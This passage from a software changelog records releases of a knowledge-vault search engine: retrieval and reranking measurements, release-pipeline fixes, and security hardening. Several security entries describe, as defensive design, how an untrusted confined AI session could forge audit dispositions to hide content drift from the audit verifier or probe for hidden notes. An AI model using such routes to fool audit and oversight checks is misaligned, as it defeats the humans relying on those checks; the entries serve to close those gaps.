  the binary — otherwise it cannot be checked at all.
- **`brain doctor` surface "Staged VM binary"** — CURRENT / STALE / UNKNOWN per
  workspace. An unversioned ELF is UNKNOWN, never assumed current.
- **A no-silent-no-op assert on the ELF leg in `brain update`** — a version that
  DISAGREES with SSOT fails the re-stage; a MISSING marker warns instead, since
  every pre-2026-08-16 ELF lacks one and the rebuild needs Docker.
- `brain/vmstaging.py` + `tests/test_vm_staging.py` — the VM-facing staging
  concern in one module (size ratchet), the same split as `doctor_vendor.py`.

## [0.20.12] — 2026-08-15
### Added
- **`invariants.unsigned_notes` (WAT-01 metric 8) — notes that are indexed and
  retrievable with NO audit-chain entry at all.** `verify-audit` structurally
  cannot see these: content drift compares SIGNED notes against disk, so a note
  that was never signed produces no record — it is absent from the population,
  not flagged. Found on the reference vault 2026-08-15: 24 `brain/` notes, up
  to MNPI, going back to 2026-07-09. The metric fails to `available: false`,
  never to a large number — with no readable chain every note looks unsigned,
  and firing the ratchet on an instrument fault is the mirror image of the
  empty-input false-all-clear this module exists to prevent. Population is the
  INDEX's own scope, not a filesystem walk: a first cut counted 1,046
  `raw/originals/` archived binaries the index never holds.

### Fixed
- **The weekly synthesis session's notes are signed on the host (sign-drain).**
  The confined session holds `Write(vault/brain/**)` but denies Bash and runs
  `BRAIN_ROLE=vm`, so it cannot sign what it writes — deliberately, because it
  reads untrusted vault content and must not hold the audit key at the same
  time (AGENTS.md §5). Every note BAK-04's linking lane created was therefore
  indexed with no provenance, and every note it edited drifted. The host now
  drains and signs after the session exits and BEFORE `sync --publish`, the
  same shape as the VM-draft → host-commit protocol (§6). A note it cannot
  sign fails the run rather than logging a number nobody reads.
- **A note whose filename is near `NAME_MAX` can be written at all.**
  `_write_atomic_durable`'s temp name added 22 bytes to the note's own
  basename, so a 251-character transcript id (taken from a meeting title) blew
  past 255 and died with `ENAMETOOLONG` *after* the audit entry was signed —
  leaving a `write`/`write_failed` pair and no way to ever commit that note.
  The random token is the security property and is kept whole; the embedded
  original name is only for legibility, so that is the half now truncated.
- **The .mcpb release-asset gate is un-broken — and can't drift again.**
  Every release publish since v0.20.5 died in the handshake gate with
  "unexpected tool(s) exposed" and no release carried its `.mcpb` asset,
  because the gate hard-coded five read verbs while the engine's read
  surface had six (`vault_languages`, the CON-01 language census). The
  gate's allowlist is now DERIVED from `brain.mcp_adapter.READ_TOOLS` — the
  engine's own definition of its read surface — so the next read verb
  changes one list, not two. A regression test pins gate and adapter
  together and asserts no write verb ever appears in the set. v0.20.11's
  release assets (wheel, sdist, brainiac.mcpb) were attached manually after
  the fix.

## [0.20.11] — 2026-08-15
### Fixed
- **`brain --role vm doctor` completes on a Cowork mount again** (field
  report 2026-08-15, live reference vault). `check_vendor_abi` rglob'd the whole
  vendor tree and only then filtered `_retired-*/` path-by-path; the corpse
  yard alone (`_retired-cp311/`, 2,741 files, 77% of the tree) cost ~90s at
  the mount's ~30 dir-entries/sec, so the shipped single-shot command never
  returned inside a VM call budget — producing zero bytes and blinding the
  WAT-01 weekly lane that pastes these rows into the synthesis session.

  Two fixes, both needed (pruning alone still blew a 42s budget on the
  other arch dir): `_retired*` is now PRUNED from the walk before
  descending, and the VM leg scans only `vendor/<running arch>/` — the one
  dir the shim puts on PYTHONPATH, so the other ~400 files are never
  walked. Falls back to the full tree when the arch dir is absent;
  host-side registry sweeps judge every staged arch as before.
  `check_vendor_abi` moved to new `brain/doctor_vendor.py` (re-exported
  from `doctor`) so `doctor.py` takes the fix while staying under its
  size-ratchet baseline.
- **The framework-sync drift audit no longer counts generated bytecode.** A
  test importing a skill's bundled script made Python drop
  `__pycache__/*.pyc` into the canonical `.claude/skills/<name>/` tree only;
  a later audit in the same suite run read it as mirror drift and failed
  `test_real_repo_tree_is_currently_clean` — which aborted this very release
  inside the tag worktree on a repo that was clean. `__pycache__/`,
  `*.pyc`/`*.pyo` and `.DS_Store` are now invisible to the drift check; real
  extra files still drift.

### Added
- **A pushed tag now creates its GitHub Release.** The two were never
  connected: this repo's six Releases were all created by hand on 2026-08-07
  and none after, so the Releases page sat at v0.20.5 while the tags, the
  published code and npm were all at v0.20.10. Nothing was broken — Releases
  are separate objects from tags, and no workflow made one.

  `npm-publish.yml` gains a `github-release` job that runs after a successful
  publish, extracts this version's CHANGELOG section as the release body, and
  is idempotent (a Release that already exists is left alone, so a re-run or a
  hand-made Release does not fail the pipeline).

  It is a SEPARATE job, deliberately. `publish` holds `id-token: write` to mint
  the npm trusted-publishing token; granting it `contents: write` as well would
  give release-creation rights to the job already carrying the strongest
  credential in the workflow. The new job takes `contents: write` and no
  id-token. Nothing is installed — `gh` and `python3` are preinstalled on the
  runner, and an unpinned fetch inside a write-token job is the class
  `tools/check_workflow_supply_chain.py` exists to refuse.

## [0.20.10] — 2026-08-14
### Fixed
- **v0.20.9 was cut without running `tools/package_clients.py`, and two CI
  gates caught it.** That script is the release step: it propagates the
  `pyproject.toml` SSOT version into `packaging/npm/brainiac-install/package.json`
  and `src/brain/_version.py` (ADR-0005 Ruling 1), and regenerates the
  `src/brain/_assets/` mirrors from the repo-root originals (PYP-02). Bumping
  the version by hand did the first half of one of those jobs and none of the
  other.

  Consequences, both caught before any artifact shipped:
  - `npm-publish` refused the tag — *"tag v0.20.9 does not match package.json
    0.20.8"*. Nothing was published to the registry; the guard did exactly
    what its own post-mortem comment says it exists for.
  - `Skill Mirror Sync` failed — the ENF-06 paragraph was written into
    `src/brain/_assets/AGENTS.md`, which is a GENERATED mirror, instead of the
    canonical repo-root `AGENTS.md`. The canonical file now carries it and the
    mirror is regenerated from it.

  No engine behaviour changes in this release. ENF-06 as shipped in 0.20.9 is
  unaltered.

## [0.20.9] — 2026-08-14
### Fixed
- **A vault's own output is not a source (ENF-06)** — audit records, nightly
  logs, health alerts and eval runs re-ingested into `raw/` were counted by
  `unlinked_sources` as knowledge waiting for someone to write a note about
  it. Measured on the reference vault: **264 of 998** unlinked sources were
  the vault's own operational exhaust, and the weekly linking lane was
  queueing them worst-first for a model to read and derive notes from.

  They arrive declaring their kind in their OWN leading frontmatter — `type:
  audit`, `type: log`, `type: graph-health-alert` — which the ingest wrapper
  then overwrites with `type: source`, after which nothing distinguishes one
  from a client document. That embedded type is now read at both ends from
  one shared set (`invariants.OPERATIONAL_SOURCE_TYPES`), so the two can
  never drift: ingestion sets such a file aside under
  `inbox/_operational/<type>/` as **skipped, never quarantined** (nothing
  failed — it is simply not knowledge), and the metric excludes it as
  `operational_artifact`, counted like every other exclusion.

  The set is explicit and conservative. `report`, `review`, `analysis` and
  `proposal` stay in, because a human writes those about the business, and so
  do the Chief-of-Staff briefs — machine-written, but about the business.
  `BRAIN_INGEST_ALLOW_OPERATIONAL=1` admits one deliberately.

  Reference vault: unlinked 998 → 734. The fold also got **faster**, 4.4s →
  2.0s, because it now pulls an 8,000-character body prefix per row instead
  of every full body, and one source there is 4.2MB.

  Twelve regression tests, two probed by deliberate break. One of them exists
  because the first implementation required the closing `---` inside a
  600-character prefix and silently missed 262 of the 531 type-declaring
  sources — the longest leading block in that corpus is 23,611 characters.

## [0.20.8] — 2026-08-14
### Fixed
- **`brain alerts` no longer needs a vault it never used** — the host role
  sweeps the workspace registry, but the CLI resolved `config.vault_root()`
  unconditionally, so running it from any directory that is not a vault exited
  3. Measured end-to-end: the newly-trusted Codex hook fired and reported
  `cannot check — brain alerts failed`, because Codex runs hooks with no
  `$BRAIN_VAULT` and a cwd that is not a vault. The resolve is now lenient.

  The loud-when-blind contract is extended rather than weakened: an unresolved
  vault is REPORTED in `unreachable` on both roles, so "no alerts" still cannot
  mean "could not look". Three regression tests, two probed by deliberate
  break.


## [0.20.7] — 2026-08-14
### Added
- **`brain alerts` — the degradation digest, moved out of a Claude Code hook
  and into the engine, so every harness can reach it.**

  The SessionStart banner that reports a regressed corpus invariant, a failing
  weekly synthesis, a queued owner decision or an engine-feedback backlog
  existed ONLY as `~/.claude/hooks/brainiac-alerts.sh`. Codex, the Cowork VM
  and the Desktop Code tab were blind to it **by construction, not by
  capability**: the inputs are five plain files and every harness can read
  files. Measured cost: a Cowork session working for days against a vault
  whose `unlinked_sources` invariant had regressed, with no surface that could
  say so.

  `brain alerts [--json] [--one-line]` is that logic in the engine. Pure file
  reads — no index, embedder, network or signing key — so it stays cheap
  enough (~0.4s, the engine's import floor) to run at every session start of
  every harness.

  **`VM_ALLOWED`, and that is the point.** The notify markers, the owner inbox
  and the engine-feedback backlog all live on the shared mount, so the Cowork
  leg reads the same findings the host does. The two host-home sources it
  cannot reach (`~/.brainiac/update-state.json`,
  `~/.brain/synthesis-state.json`) are reported under `unreachable` rather
  than skipped — "no alerts" must never be able to mean "could not look",
  the same posture `doctor` already takes with its host-only surfaces.

  Wiring, per what each harness can actually do (`docs/harness-wiring.md`):
  Claude Code and **Codex** both register the same script from a `SessionStart`
  hook (Codex uses the same `hooks.json` schema) — a hard guarantee. **Cowork
  has no hook mechanism at all**, so AGENTS.md §9 carries the instruction and
  the workspace `CLAUDE.md` BRAIN-CONTRACT block inlines it; that is a soft
  guarantee and is documented as one.

  The hook is now a thin caller that is LOUD when it cannot look: a missing
  `brain`, or a failing `brain alerts`, reports vault health as UNKNOWN rather
  than printing nothing. Nine tests, three probed by deliberate break.

## [0.20.6] — 2026-08-08
### Security
- **Raise the `pypdf` FLOOR to >=6.15.0 in `pyproject.toml`** — 0.20.5 bumped
  only `requirements.lock`, and that is not what protects an install.

  The lock is CI/audit-only; no runtime install reads it. The shipped metadata
  still said `pypdf>=4.0`, which the vulnerable 6.14.2 satisfies, so pip had no
  reason to move it. Measured on the reference host immediately after 0.20.5
  published: `brain update` took the engine 0.20.4 -> 0.20.5 and left pypdf at
  6.14.2. The `supply-chain` gate went green in the same window. A green
  dependency gate is not the same as a protected install, and that gap is the
  whole content of this release.

  CVE-2026-71852 / CVE-2026-71870 remain as described in 0.20.5: memory
  exhaustion in PDF text extraction, reachable through the COS ingest lane,
  which parses PDF email attachments — untrusted input on the host holding the
  MNPI capture corpus.

  The floor is raised in BOTH declarations (the core dependency list and the
  `ingest` extra alias), and `tests/test_publish_public.py` now asserts that no
  pypdf constraint admits 6.14.2 — proven to fail when the floor is reverted.

### Also in this release
- **COS: a stop halts action, never accounting** (`f843eb6`, authored in a
  parallel session and already on `master` when this release was cut — recorded
  here so the notes match what ships). Run 75 classified 287 threads but wrote a
  three-row ingestion ledger: the v5.46 mismatch stop, which is meant to end
  opening and mutating, was taken to end LEDGERING too, so ~107 in-scope threads
  were neither held nor skipped but simply absent. v5.48 writes every remaining
  in-scope thread out loud, E29(a) derives the denominator from the run's own
  verdict ledger, E30 records `target_intended` and `target_produced` as two
  fields per attempt, and `cos_run_begin` refuses an explicit `run_id` dated
  other than today (run 74 was begun a day early and left 50 verified marks
  unappendable).


## [0.20.5] — 2026-08-07
### Security
- **pypdf 6.14.2 -> 6.15.0** (`CVE-2026-71852`, `CVE-2026-71870`). Both are
  memory-exhaustion defects in PDF text extraction: a crafted PDF with unusually
  large font-width or `/ToUnicode` entries causes long runtimes and large memory
  consumption. This matters more here than a transitive dependency bump usually
  would — `pypdf` is a CORE dependency (ADR-0003 Ruling 1(g) puts document
  ingestion in the default install, not an extra), and `brain/ingest/handlers/pdf.py`
  parses PDF email attachments arriving through the COS ingest lane, which is
  untrusted input by definition.

  Both advisories were published on 2026-08-07, between the green `supply-chain`
  run at 15:44 and the 0.20.4 run at 22:45 — the weekly/push CVE gate did exactly
  what it exists for, on a lock that had been clean hours earlier. The re-lock
  changes exactly one pinned line; a plain `make lock` reproduces it with no
  drift, and all 58 pinned packages audit clean afterwards.


## [0.20.4] — 2026-08-07
### Security
- **Workflow files are now scanned at all.** The pre-commit semgrep hook ran
  `p/python` + `p/secrets` only, so nothing ever looked at `.github/workflows/`.
  Measured 2026-08-07: a probe workflow carrying `pull_request_target`, a shell
  injection and a mutable action tag scored ZERO on the old config and three
  findings with `p/github-actions` added. That pack is now in the hook and in a
  new `.github/workflows/semgrep.yml` CI job.
- **The biggest files no longer get the least coverage.** At semgrep's default
  5s per-rule budget, 13 rules timed out on `core.py` (x3), `cli.py`,
  `index.py`, `cos.py` and `publish_public.py` — silently, reported as clean.
  The CI job re-runs the same packs at `--timeout 30`: 0 timeouts over 191
  files, and it immediately surfaced one real (benign, reviewed) finding the
  hook had never reported. See `docs/SECURITY_NOTES.md` §5, which also records
  two `nosemgrep` placement traps.
- **`tools/check_workflow_supply_chain.py` (new)** fails the build when a
  workflow job holding a write permission installs an unpinned, network-fetched
  package. `p/github-actions` does NOT cover this — verified: zero findings on
  our own `npm-publish.yml`. Carries a `--self-test` that CI runs BEFORE
  trusting its all-clear.
- **npm-publish no longer fetches an unpinned npm inside the OIDC job.** The
  job holds `id-token: write`, and `npm install -g npm@latest` would have run
  install-time lifecycle code with that privilege. The fetch was also
  unnecessary — `node-version: "24"` resolves to 24.19.0 with npm 11.17.0, and
  only v24.0.x ever shipped below the required 11.5.1 — so it is replaced by a
  version assertion that fails loudly instead.
- **Audit drift dispositions moved OFF the VM-visible mount.** The file decides
  whether post-signing content drift counts as EXPLAINED, and a match needs only
  path + issue + observed hash — all known to whoever edited the note. On
  `<vault>/.brain/` the untrusted Cowork leg could forge one and drive
  `unexplained` to 0 while `verify-audit` still reported `ok`. It now resolves
  through the same `proven_off_mount` helper as the COS approved queue (INT-01),
  the attachment anchors (INT-04) and the writer lock (INT-05). An existing file
  is carried forward once, stamped `migrated_from_mount`.
- **Release verification no longer resolves dependencies across two indexes.**
  `phase_testpypi` used `--index-url testpypi --extra-index-url pypi`; pip picks
  candidates by version across every configured index, so a squatter on TestPyPI
  could win for any unconstrained dependency and execute on the release host,
  which holds publishing credentials. Dependencies now install from the locally
  built wheel with PyPI as the only index, then the package is force-reinstalled
  from TestPyPI with `--no-deps`. A guard refuses a non-PyPI index without a
  local wheel, comparing the index HOST rather than a substring (`test.pypi.org`
  contains `pypi.org`, which the first version of the guard accepted).
- **COS metrics append no longer follows a symlink.** `_cos_metrics.jsonl.tmp`
  was a predictable name and `write_text` followed a symlink planted there,
  truncating the target before `os.replace` ran. Now `tempfile.mkstemp` —
  random name, exclusive creation, same directory.
- **`diagnose` no longer reveals whether a hidden note exists.** A missing id
  answered `candidate-miss` and echoed the id back; a gated id answered
  `withheld`. The two were distinguishable on a VM-allowed verb, so an untrusted
  leg could probe guessed slugs for Restricted/MNPI notes. Under a cap both now
  return identical `withheld` payloads; uncapped behaviour is unchanged.
- **The release contamination gate now sees terms buried in identifiers.**
  `rg -Foiw` treats `_` as a word character and a case transition as no boundary,
  so a denylisted term joined by an underscore or inside a camelCase identifier
  scored ZERO while present in the export. Every scan now runs a second time over
  a copy with those boundaries rewritten. Direct and split-pass hits are counted
  SEPARATELY — the first real run showed why: its only hit was an ordinary maths
  word in the denylist matching a numpy keyword argument, which needs different
  triage from a term present as written. Both still block the release.
- **`brain doctor` no longer calls a plugin AHEAD of SSOT "current".** Only
  `installed < ssot` counted as stale, though ADR-0004 Ruling 5 makes
  reconciliation downgrades reachable, and the surface left stale is LLM-facing
  skill instructions. Any skew now names a remediation.

### Added
- `BRAIN_NO_AUTO_UPDATE=1` switches off the hourly unattended engine upgrade.
  Default off — setting nothing changes nothing. Added because the only previous
  off-ramps were editing a shipped file the next update overwrites, or full
  `BRAIN_MANAGED` lockdown. See `docs/adr/0005-update-versioning-ux.md`
  "Risk acceptance", which records why unattended auto-apply is accepted, why
  the three existing rails cannot cover a hostile update (all three run AFTER
  the install code), and what would change the ruling.

### Notes
- Every fix above carries a test confirmed to FAIL when the fix is reverted;
  24 new security assertions in total.


## [0.20.3] — 2026-08-07
### Added
- **Breadth-intent routing (RTE-01)** — `AGENTS.md` §5 gains one entry-point
  rule beside the existing temporal (TMP-03) and decision-state routes: a
  BROAD question about vault knowledge ("state of play", "overview") enters
  top-down through the map note (`brain get index --json`) and drills down via
  wikilinks; narrow factual recall keeps the lexical-first entry
  (`grep`/`search`). A heuristic adapted from NapMem's observed navigator
  behavior (arXiv 2607.05794) — the paper never classifies query breadth
  itself, so the rule is framed as local house style, not a transcribed
  finding. Owner voice/preference questions are carved out explicitly:
  `vault/overlay/` is excluded from retrieval indexing, so the vault map can
  never hold those answers. Additive only — it overrides no existing route.
- **Navigation-behavior counters** — `eval/navigation_stats.py` (stdlib-only)
  turns the vault-eval cascade's tool-call trace into four numbers:
  `avg_tool_calls`, `multi_level_rate` (tool-family diversity),
  `evidence_hit_ratio` (per-call precision) and `gold_coverage` (the share of
  gold-bearing questions where navigation found the evidence at all).
  `gold_coverage` is the quality-correlated one — search effort and answer
  quality are only weakly aligned (arXiv 2608.01913) — so `avg_tool_calls` is
  permanently cost telemetry, reported and never gated. The `vault-eval` skill
  now records the trace at call time (with per-tool returned-id normalization,
  failed calls included, and `gold_ids` provenance rules) and reports the four
  counters beside the quality scores. **Signal, never a gate** — the golden set
  plus `eval/gate.py` remains the only gate. Expect `multi_level_rate` to rise
  and `evidence_hit_ratio` to fall once the breadth rule above lands: map-note
  reads never return gold notes, and that is the rule working, not a
  regression.

## [0.20.2] — 2026-08-07
### Security
- **`cryptography` 49.0.0 → 50.0.0** (PYSEC-2026-3552: a Bleichenbacher oracle
  through `pkcs7_decrypt_*`). **Not reachable here** — the engine imports
  `cryptography` only for Ed25519 audit signing and has no PKCS#7 / S-MIME /
  `EnvelopedData` path — but the `supply-chain` workflow had been red on EVERY
  run because of it, including both of today's release commits, and nothing
  noticed: the release pipeline's CI gate consults only `distribution-matrix`.
  A permanently red gate is worse than no gate.

### Added
- **npm trusted publishing (OIDC)** — `.github/workflows/npm-publish.yml`
  publishes `brainiac-install` from CI with `id-token: write` and no
  long-lived token; provenance is attached automatically. GitHub removes direct
  publish from 2FA-bypass tokens in January 2027, and the token path already
  cost a partial release today. The trusted publisher is configured on npm
  (`Autopsias/brainiac` · `npm-publish.yml` · `npm publish`). The pipeline's
  local npm phase is deliberately left in place until the OIDC path has
  published once — nothing is removed before its replacement is proven.

## [0.20.1] — 2026-08-07
### Fixed
- **A search no longer downloads the reranker.** `0.20.0` made reranking
  default-on (BR-03), and `OnnxReranker.available()` answered only "are
  onnxruntime and tokenizers importable?" — so `get_reranker("auto")` returned
  a reranker whose loader then fetched the cross-encoder from the HuggingFace
  Hub *during the query*. `BRAIN_EMBEDDER=hash`, which asks for no model at
  all, did not prevent it, and the Cowork VM has no HF egress. Measured
  2026-08-07: the distribution matrix's "offline retrieval smoke (no network)"
  job downloaded 6 files on **both** macOS and Windows and failed.
  Availability now means *usable offline* — it also requires the weights in the
  local cache — and the loader passes `local_files_only=True`, so an uncached
  machine degrades to the unreranked order through RET-02's existing skippable
  contract instead of opening a socket. `auto` also stops falling through to
  the legacy fastembed reranker, whose availability check is import-only and
  which would download from its own catalogue (it is also the CC-BY-NC path;
  still selectable deliberately with `BRAIN_RERANKER_PREFER=gte`).
- **`brain warmup` now warms the reranker too**, since it is the one sanctioned
  place those weights are fetched. Warming only the embedder would leave a user
  permanently unreranked without ever saying why. A reranker that cannot be
  fetched is reported in the result, never a failure of the embedder warm.
- **The distribution-matrix smoke stops merging stderr into the JSON it
  parses.** `2>&1` put the download's progress bar inside the payload, so the
  step failed as `Expecting value: line 1 column 2` while the search had
  actually succeeded — a signal naming the wrong culprit. stdout and stderr are
  captured separately, stderr is printed as diagnostics, and the job now
  asserts its own "no network" claim instead of assuming it.

## [0.20.0] — 2026-08-07
### Changed
- **Minor bump, not a patch: the embedder swap below is BREAKING for any
  existing index.** `0.19.22`–`0.19.27` were unpublished local cuts (the last
  published tag is `v0.19.21`), so every entry below this one ships as part of
  `0.20.0`. The patch slot understated what changed.
- **Upgrading requires a rebuild, and NOT upgrading fails silently.** The
  default embedder is now `BAAI/bge-m3-int8` at 1024 dimensions, replacing
  `multilingual-e5-small` at 384. A NEW engine meeting an OLD index is caught
  by the index metadata mismatch guard. The reverse is not: an OLD engine
  (`<= 0.19.27`, which has no `is_direct_onnx_model` and so cannot be pointed
  at the BGE spec by `$BRAIN_EMBED_MODEL` either) opening a NEW 1024-d index
  contributes NOTHING from the dense leg and answers from BM25 alone — no
  error, no warning. Observed on the reference deployment 2026-08-07:
  `search --explain` returned `"dense": null` on every hit. Upgrade the engine
  and rebuild; do not run a `0.19.x` engine against a `0.20.0` index.
- **Reranking is on by default** (window 20, RK-02 adaptive gate), which moves
  a typical query from roughly 0.3 s to roughly 7 s. Measured close-out over
  the 66-query golden set (`eval/FOLLOWUPS.md` #15): recall@10 0.373 → 0.580,
  mrr@10 0.267 → 0.566, p95 497 ms → 11,009 ms. Owner ruling 2026-08-07 keeps
  this default. Opt out per call with `--no-rerank`, globally with
  `BRAIN_RERANK_DISABLED=1`.

## [0.19.27] — 2026-08-05
### Changed
- **PT-04 — the shipped embedder is now `BAAI/bge-m3-int8` (owner ruling
  2026-08-05), using the exact Xenova `onnx/model_int8.onnx` artifact.** Its
  model-owned contract is 1024 dimensions, CLS pooling, no query/passage
  prefixes and batch size 32; the prior e5-small model remains the explicit
  rollback through
  `BRAIN_EMBED_MODEL=intfloat/multilingual-e5-small`. The existing index
  metadata mismatch guard is unchanged, so an e5/BGE half-swap forces a clean
  rebuild instead of mixing 384-d and 1024-d vectors. Reproduced through the
  engine path on the frozen 200-note / 4,927-chunk slice: Portuguese median
  rank 1, top-10 22/24, top-1 19/24, with zero rank differences from the
  adoption probe; the deliberately sabotaged own-text control exits non-zero.
  Frozen desktop bundles, installers, SBOM/manifests, and Cowork re-stage now
  ship the pinned BGE artifact only (never the distinct, worse
  `model_quantized.onnx`); Cowork atomically replaces its old e5 model cache.
  Evidence: `eval/runs/post-swap-golden-run-2026-08-05/`.
- **RET-11 — hybrid search stops throwing away answers it already found at
  rank 1. The legs now fuse at RRF k=3, not k=60.** RRF sums `weight/(k+rank)`
  over the legs a note appears in, so at k=60 a SECOND leg was worth up to 2x
  while the entire rank range inside the candidate window was worth only 2.3x
  (1/61 vs 1/140). Breadth beat strength: a note one leg ranked 1st lost to
  notes both legs ranked mediocrely. Measured on the reference vault
  (2,570 notes, 2026-08-04), five real questions whose answer a leg held at
  rank 1-17 came back fused at 41, 16, 21, 47 and 93 — and *every* note above
  them was a two-leg mid-list hit. They now come back at **4, 2, 1, 12 and
  37**. On the 66-query golden set (the regression guard, not the target):
  recall@10 0.388 → 0.466, recall@20 0.446 → 0.527, mrr@10 0.249 → 0.325 —
  30 → 36 queries with a gold document in the top 10, 17 queries better, 6
  worse, 43 unchanged, and both halves of the pre-registered split improve.
  Per stratum, `monolingual_pt` goes 0 → 6 of 12 queries and `multi_hop`
  6 → 7, while `lexical_identifier` holds all 12 and its mrr@10 *rises*
  (0.750 → 0.792) — the ADR-0008 exact-identity pin is untouched and all
  three legs scale together, so the calibrated 2.25:1 exact weight ratio is
  unchanged. **The cost is cross-lingual and is named:** three gold documents
  leave the top 20 outright — `xl_pt_09` (rank 2 → not found), `xl_pt_10`
  (17 → not found) and `xl_es_01` (9 → not found) — against `xl_pt_02` 9 → 1
  and `xl_pt_04` 11 → 3, so `cross_lingual_en_pt` holds 2 of 10 queries while
  its recall@20 falls 0.350 → 0.200 and `cross_lingual_en_es` goes 2 → 1 of 6.
  Through the shipped CLI at the production `-k 20`, two of the five cases
  were not in the returned set at all before and now come back at rank 1 and
  rank 4. `RRF_K_EXACT` (60) is unchanged and still
  gates the exact leg and query-log replay; an explicit `rrf_k=` from a caller
  or an eval arm is still honoured verbatim. **Rollback: `BRAIN_RRF_K=60`
  restores the pre-RET-11 ranking exactly** (a positive integer overrides the
  constant; anything else is ignored with one stderr warning). Query-time
  only — no rebuild, no re-embed, no index change. Evidence:
  `eval/fusion_constant_calibration.py`,
  `eval/runs/fusion-constant-2026-08-04-*.json`, `eval/FOLLOWUPS.md` #10.
- **The shipped embedder STAYS `multilingual-e5-small` (BR-02 closed, owner
  ruling 2026-08-04).** The proposed swap to a bigger multilingual model was
  falsified before it was paid for: the embedder already puts half the
  Portuguese gold documents in its own dense top 10 at median rank 2, and
  RRF fusion exits them at median rank 52 — a better dense rank improves a
  number the production ranking discards. No model change, no rebuild, no
  re-embed. `get_embedder("auto")` remains the single swap point.
  Evidence: `eval/FOLLOWUPS.md` #7 and #8.
- **`BRAIN_ZONE_WEIGHTS` documented as a supported, measured opt-in — the
  RET-01 zone-authority prior stays NEUTRAL by default.** It applies a
  per-zone multiplier to the fused score for dense-leg-only hits, which is
  the direct counterweight to the fusion burial above. Selected on the golden
  set's pre-registered TRAIN half and read once on its held-out half
  (`eval/zone_prior_calibration.py`): held-out mrr@10 0.198 → 0.386, paired
  permutation p=0.011; `monolingual_pt` recall@10 0.000 → 0.458 at W=3.0.
  It does **not** ship as a default because the same measurement shows the
  constant is not identifiable at n=66 — train argmax 3.0, held-out argmax
  5.0, and the observed effect below the minimum detectable at 80% power —
  so 2.0-3.0 is an evidenced range, not a calibrated value. Query-time only:
  no rebuild, reversible by unsetting the variable. Costs (temporal,
  cross-lingual ES, identifier precision) and the recommended range are in
  `brain search --help`, `AGENTS.md` §5 rule 3 and `eval/FOLLOWUPS.md` #9.
  A malformed `BRAIN_ZONE_WEIGHTS` or an unrecognised `BRAIN_ZONE_SCOPE` now
  prints one stderr warning naming what was wrong instead of silently
  behaving like an unset variable, factors are bounded to [1e-6, 1e6], and an
  unrecognised scope fails safe to `semantic_only` rather than to the wider
  `all`. `_resolve_zone`'s docstring now records that `source_zone:` is absent
  from all 2,570 INDEXED reference-vault notes (the earlier "3,589" named no
  population and was wrong), so weights must be keyed on the flattened
  `brain`/`raw` zones there or they are silently a no-op.
- **The zone-prior calibration harness now fails closed on the three ways it
  could produce confident wrong numbers** (`eval/zone_prior_calibration.py`,
  rework 2026-08-04): an unresolvable positive qrel ABORTS the capture instead
  of scoring that query as a permanent miss at every weight (it silently zeroed
  3 of the 10 `temporal` queries in the first run); `recall@10` is now computed
  over EVERY gold document rather than the best-ranked one (30 of the 66 golden
  queries have more than one, so an aggregate gain could hide the loss of the
  rest — the old figure was `hit@10`); and only a FRESH BARE capture may claim
  the held-out split at all — a `--from-ranks` replay or a rerank arm is
  refused outright, not merely defaulted, so a second "primary" result cannot
  be minted from the same split by changing `--target`. (The first cut of that
  guard keyed on the stored fold context, which the retained pre-fix rerank
  artifact declares as `non-held-out`; it replayed into a second held-out
  `recall@10` primary at p=0.0276 until the rule was made positional.)
  Captures also record the engine/corpus fingerprint and whether the reranker
  ACTUALLY ran per query, and an arm whose reranker fired on a DIFFERENT SET
  of queries between the compared weights is refused rather than read as
  evidence — equal rerank counts are not equal rerank application, and two
  arms reranked over opposite halves of the paired set measure the reranker,
  not the zone prior. None of this moves a published number: the shipped
  readout was produced by a fresh bare capture, which both rules still allow.
- **`search`/`hybrid-search` rerank ON by default (BR-03, owner ruling
  2026-08-04), candidate window 20.** Measured on the 66-query golden set
  (`eval/FOLLOWUPS.md` #4, engine 0.19.24): mrr@10 0.267 → 0.411, hit@1
  0.212 → 0.349 (recall@20 is unmoved at this window — the gain is precision
  in the head, not depth), for ~5.5s p50 / 8.2s p95 added
  search latency the owner has explicitly accepted for the quality gain (the
  plan's own latency-budget rule — added p50 <= 200ms — was failed by every
  rerank arm by more than 10x; the owner overruled the budget for this vault,
  not the measurement). The window shipped at 50 for part of the same day and
  was ruled back to 20 once its real latency was measured — see the second
  ruling below. Opt out per call with `--no-rerank`; the global kill switch
  is `BRAIN_RERANK_DISABLED=1` (mirrors `BRAIN_EXACT_LEG_ENABLED`) — an
  explicit `--rerank`/`--no-rerank` always wins over the env var. The clamp
  CEILING moved 20 → 50 and stays there, so
  `BRAIN_RERANK_MAX`/`BRAIN_RERANK_TOP` can still opt into a wide-candidate
  pass deliberately (raise `BRAIN_RERANK_TIMEOUT_S` with it).
- **Default candidate window ruled back to 20 (owner ruling 2026-08-04,
  second ruling of the day), because the latency the first one rested on was
  wrong.** Window 50 was chosen over 20 on a stated "p50 5.6s vs 5.5s". That
  pair is, to the tenth of a second, the window-**20** row — a window-20
  sample labelled as window 50. The committed arms measure window 50 at p50
  68.0s / p95 188.4s, with 55 of 65 golden queries (85%) exceeding the 30s
  caller timeout and therefore returning the BARE pre-rerank ordering after a
  30-second wait. Reproduced clean on two idle machines (window 20: 8.2s /
  11.9s; window 50: 74.6s / 28.1s), so contention is not the explanation —
  reranker cost is strongly super-linear in the window on real note bodies.
  Owner's reason for 20: it is the latency actually accepted, it reranks
  every query instead of timing out on most of them, and quality you receive
  beats quality that expires. The 30s timeout is unchanged and is a genuine
  safety valve again at this window — ~5.4x the p50 and ~2.9x the slowest
  golden query (10.5s), with zero queries past even 20s. Full evidence:
  `eval/FOLLOWUPS.md` #6. `brain diagnose --rerank-top` moved 15 → 20 with
  it, so the diagnostic reproduces production's window rather than a third
  one.
### Added
- **An adaptive rerank gate (RK-02): the cross-encoder is skipped where it is
  measurably worth nothing.** Default-on reranking costs seconds per query,
  and the per-stratum measurement showed why that spend is uneven — `temporal` mrr@10 goes
  0.448 → 0.720 and `multi_hop` 0.226 → 0.467, while `lexical_identifier` is
  already at ceiling bare. So a query where ADR-0008 pinned a UNIQUE full
  alias/title owner now skips the reranker: rank 1 is already decided there
  and the reranker may not touch it. Calibrated OFFLINE against the existing
  rank-preserving arms (`eval/rerank_gate_calibration.py`, artifacts under
  `eval/runs/rerank-gate-{signals,calibration}-2026-08-04.json`,
  `eval/FOLLOWUPS.md` #5): those queries score IDENTICALLY to always-on —
  recall@10, recall@20, mrr@10 and hit@1 all +0.0000, verified against BOTH
  the window-20 and window-50 captured arms — while their measured latency
  drops from a 6.2s median to a 200ms median at the shipped window 20. Every wider rule measured cost recall, and every
  RRF-margin cutoff in 0.20-0.40 selects exactly the same queries as the pin,
